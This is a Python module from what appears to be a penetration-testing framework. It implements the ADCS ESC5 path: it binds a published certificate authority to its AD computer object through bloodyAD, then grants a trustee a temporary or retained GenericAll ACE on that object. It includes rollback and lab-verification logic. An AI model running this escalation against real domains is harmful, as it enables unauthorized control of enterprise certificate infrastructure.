"""ESC5 CA-computer ACL path, bound to a published CA and its exact AD object."""
from __future__ import annotations

import json
import re
from typing import Any

from .. import states
from ..adcs_ca_info import run_ca_info
from ..recommend import ParamSpec, ParamValue, values
from .adcs_esc5 import ADCSESC5Executor
from .base import CAP_CONTROL, Capability, ControlGrant, StepRecord, redact_argv


_HOST = re.compile(r"^[A-Za-z0-9](?:[A-Za-z0-9-]*[A-Za-z0-9])?(?:\.[A-Za-z0-9](?:[A-Za-z0-9-]*[A-Za-z0-9])?)+$")
_GUID = re.compile(r"^[0-9a-f]{8}-(?:[0-9a-f]{4}-){3}[0-9a-f]{12}$", re.I)


def _valid_host(value):
    return isinstance(value, str) and len(value) <= 253 and bool(_HOST.fullmatch(value))


class ADCSESC5CAComputerExecutor(ADCSESC5Executor):
    technique = "ADCS-ESC5-CA-COMPUTER"
    verified_recipe = True  # ordinary CLI discovery, default rollback and retention proved in owned lab
    recipe_ref = (
        "published CA DNS host -> exact AD computer object -> temporary GenericAll "
        "ACE -> DACL readback -> verified restore or explicit retention"
    )

    def param_specs(self, ctx, finding):
        entity = finding.entity or {}
        return [
            ParamSpec("ca_host", "target_host", "Published CA DNS host.",
                      entity.get("ca_host") or finding.host or None,
                      "Must match exactly one forest Enrollment Services CA.",
                      validator=lambda value: None if _valid_host(value)
                      else "must be a DNS host name"),
            ParamSpec("ca", "free", "Published CA name.", entity.get("ca"),
                      "Disambiguates multiple CAs on the selected host.", required=False),
            ParamSpec("trustee", "free", "Principal receiving temporary GenericAll on the CA computer.",
                      entity.get("trustee") or ctx.config.username or "",
                      "A new ACE must be absent in the baseline DACL."),
        ]

    def target_identity(self, ctx, finding, params) -> dict[str, Any]:
        return ctx.config.resolve_target_identity(values(params)["ca_host"])

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"read published CA {v['ca'] or '(unique on host)'} and bind its DNS host to {v['ca_host']}",
            "find the exact AD computer object by dNSHostName and verify GUID, class, and domain DN",
            "read its baseline DACL and require operator WriteDACL or GenericAll",
            f"add and read back a new GenericAll ACE for {v['trustee']}",
            ("retain the verified ACE" if ctx.config.retain_access else
             "remove the ACE and independently verify its absence"),
        ]

    def _resolve_computer(self, ctx, host, ca_name, steps):
        cfg = ctx.config
        if not _valid_host(host):
            return None, "ca_host_invalid"
        info = run_ca_info(ctx)
        cas = info.get("certificate_authorities") or []
        matched = [row for row in cas if (row.get("dns_host_name") or "").casefold()
                   == host.casefold() and (not ca_name or row.get("name", "").casefold()
                   == ca_name.casefold())]
        found_ca = info.get("status") == "complete" and len(matched) == 1
        steps.append(StepRecord("bind_published_ca_host", found_ca, [], None))
        if not found_ca:
            return None, "ca_publication_unconfirmed"
        domain_dn = ",".join("DC=" + part for part in cfg.domain.split("."))
        secret = cfg.nt_hash or cfg.password
        if not cfg.username or not secret:
            return None, "operator_credentials_unavailable"
        argv = ["bloodyAD", "-d", cfg.domain, "-u", cfg.username, "-p", secret,
                "-H", cfg.dc_ip, "-i", cfg.dc_ip, "--json", "get", "search",
                "--base", domain_dn,
                "--filter", "(&(objectClass=computer)(dNSHostName=" + host + "))",
                "--attr", "sAMAccountName,dNSHostName,objectClass,objectGUID"]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s)
        row = None
        if res.returncode == 0 and not res.error and not res.timed_out:
            try:
                rows = json.loads(res.stdout or "")
                if isinstance(rows, list) and len(rows) == 1 and isinstance(rows[0], dict):
                    row = rows[0]
            except (TypeError, ValueError):
                pass
        dn = row.get("distinguishedName") if row else None
        classes = row.get("objectClass") if row else None
        valid = (isinstance(dn, str) and dn.casefold().endswith("," + domain_dn.casefold())
                 and isinstance(classes, list)
                 and "computer" in {str(item).casefold() for item in classes}
                 and isinstance(row.get("sAMAccountName"), str)
                 and row["sAMAccountName"].endswith("$")
                 and isinstance(row.get("dNSHostName"), str)
                 and row["dNSHostName"].casefold() == host.casefold()
                 and isinstance(row.get("objectGUID"), str)
                 and bool(_GUID.fullmatch(row["objectGUID"])))
        steps.append(StepRecord("bind_ca_computer_object", valid, redact_argv(argv), res.returncode))
        return (dn, None) if valid else (None, "ca_computer_unconfirmed")

    def execute(self, ctx, finding, params):
        v = values(params)
        steps, errors = [], []
        dn, error = self._resolve_computer(ctx, v["ca_host"], v["ca"], steps)
        if error:
            errors.append(error)
            return self._artifact(steps, {"classifier": "not_required", "op": None},
                                  {"applied": False, "rollback": {"performed": False,
                                   "verified": False, "method": None}}, None, False, errors)
        acl_spec = ParamSpec("pki_object_dn", "free", "Exact CA computer DN.", dn,
                             "Bound by published CA and directory readback.")
        delegated = {"pki_object_dn": ParamValue(acl_spec, dn, "discovery"),
                     "trustee": params["trustee"]}
        artifact = super().execute(ctx, finding, delegated)
        artifact["steps"] = [step.as_step() for step in steps] + artifact["steps"]
        return artifact

    def chain_eff(self, ctx, finding):
        return frozenset({states.control_for(self._params(ctx, finding)["ca_host"].value)})

    def produced(self, ctx, finding, params, artifact):
        if not artifact.get("complete"):
            return []
        mutation = artifact.get("mutation") or {}
        if mutation.get("retained") is not True and not (
                ctx.composed and artifact.get("teardown_obligation")):
            return []
        v = values(params)
        return [Capability(state=states.control_for(v["ca_host"]), channel=CAP_CONTROL,
                           value=ControlGrant(v["trustee"], v["ca_host"], "GenericAll"),
                           principal=v["trustee"])]
